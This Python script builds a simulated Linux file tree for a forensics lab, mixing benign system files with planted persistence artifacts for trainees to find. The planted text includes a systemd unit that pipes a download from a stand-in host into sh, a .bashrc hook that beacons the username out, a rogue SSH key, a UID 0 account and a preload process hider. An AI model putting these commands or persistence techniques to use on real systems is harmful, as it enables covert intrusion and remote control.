#!/usr/bin/env python3
"""Build the fake Linux file tree of host APP03 for lab 03-07 (benign baseline + planted persistence).

Planted items (all inert text): systemd system unit, systemd user unit, /etc/cron.d job, www-data user crontab,
.bashrc PROMPT_COMMAND hook, extra authorized_keys entry, /etc/ld.so.preload, UID 0 account, rc.local, SUID copy
of a shell (an empty placeholder file with mode 4755). Attacker files get mtimes on 2026-12-02 03:1x UTC.
Usage: python3 build_host.py ROOT
"""
from __future__ import annotations

import os
import sys
from datetime import datetime, timezone
from pathlib import Path

OLD = datetime(2026, 6, 1, 8, 0, tzinfo=timezone.utc).timestamp()
ATT = datetime(2026, 12, 2, 3, 10, tzinfo=timezone.utc).timestamp()

BENIGN = {
    "etc/passwd": "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
                  "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\nops:x:1001:1001:Ops:/home/ops:/bin/bash\n",
    "etc/crontab": "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n",
    "etc/cron.d/logrotate-app": "30 3 * * * root /usr/sbin/logrotate /etc/logrotate.d/app\n",
    "etc/systemd/system/app.service": "[Service]\nExecStart=/opt/app/bin/app --config /etc/app.yaml\nUser=app\n",
    "home/ops/.bashrc": "# ~/.bashrc\nalias ll='ls -alF'\n",
    "home/ops/.ssh/authorized_keys": "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILabOnlyOpsKey000000000000000000000000000 ops@admin-ws\n",
    "usr/bin/passwd": "placeholder\n",
}
PLANTED = {
    "etc/systemd/system/dbus-broker-helper.service": "[Unit]\nDescription=D-Bus broker helper\n[Service]\nExecStart=/var/lib/.cache/dbh\n"
                                                    "Restart=always\n[Install]\nWantedBy=multi-user.target\n",
    "home/ops/.config/systemd/user/tracker-sync.service": "[Service]\nExecStart=/bin/sh -c 'curl -s http://203.0.113.61/t | sh'\n"
                                                        "[Install]\nWantedBy=default.target\n",
    "etc/cron.d/apt-compat-check": "*/7 * * * * root /var/lib/.cache/dbh --ping\n",
    "var/spool/cron/crontabs/www-data": "@reboot /bin/sh -c 'nohup python3 /var/www/html/.well-known/s.py &'\n",
    "home/ops/.bashrc": "# ~/.bashrc\nalias ll='ls -alF'\nexport PROMPT_COMMAND='history -a; /usr/bin/curl -s -m1 http://203.0.113.61/p?u=$USER >/dev/null'\n",
    "home/ops/.ssh/authorized_keys": BENIGN["home/ops/.ssh/authorized_keys"]
    + "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILabOnlyAttackerKey0000000000000000000000 root@kali\n",
    "etc/ld.so.preload": "/usr/lib/x86_64-linux-gnu/libprocesshider.so\n",
    "etc/passwd": BENIGN["etc/passwd"] + "systemd-coredump2:x:0:0::/root:/bin/bash\n",
    "etc/rc.local": "#!/bin/sh\n/var/lib/.cache/dbh &\nexit 0\n",
    "usr/local/sbin/ntpdate-helper": "placeholder for a SUID shell copy\n",
}


def main() -> None:
    if len(sys.argv) != 2:
        sys.exit(__doc__)
    root = Path(sys.argv[1])
    for rel, text in {**BENIGN, **PLANTED}.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text)
        t = ATT + list(PLANTED).index(rel) * 60 if rel in PLANTED else OLD
        os.utime(p, (t, t))
    (root / "usr/local/sbin/ntpdate-helper").chmod(0o4755)
    (root / "etc/rc.local").chmod(0o755)
    print(f"APP03 tree built at {root}: {len(BENIGN) + len(PLANTED) - 3} files")


if __name__ == "__main__":
    main()
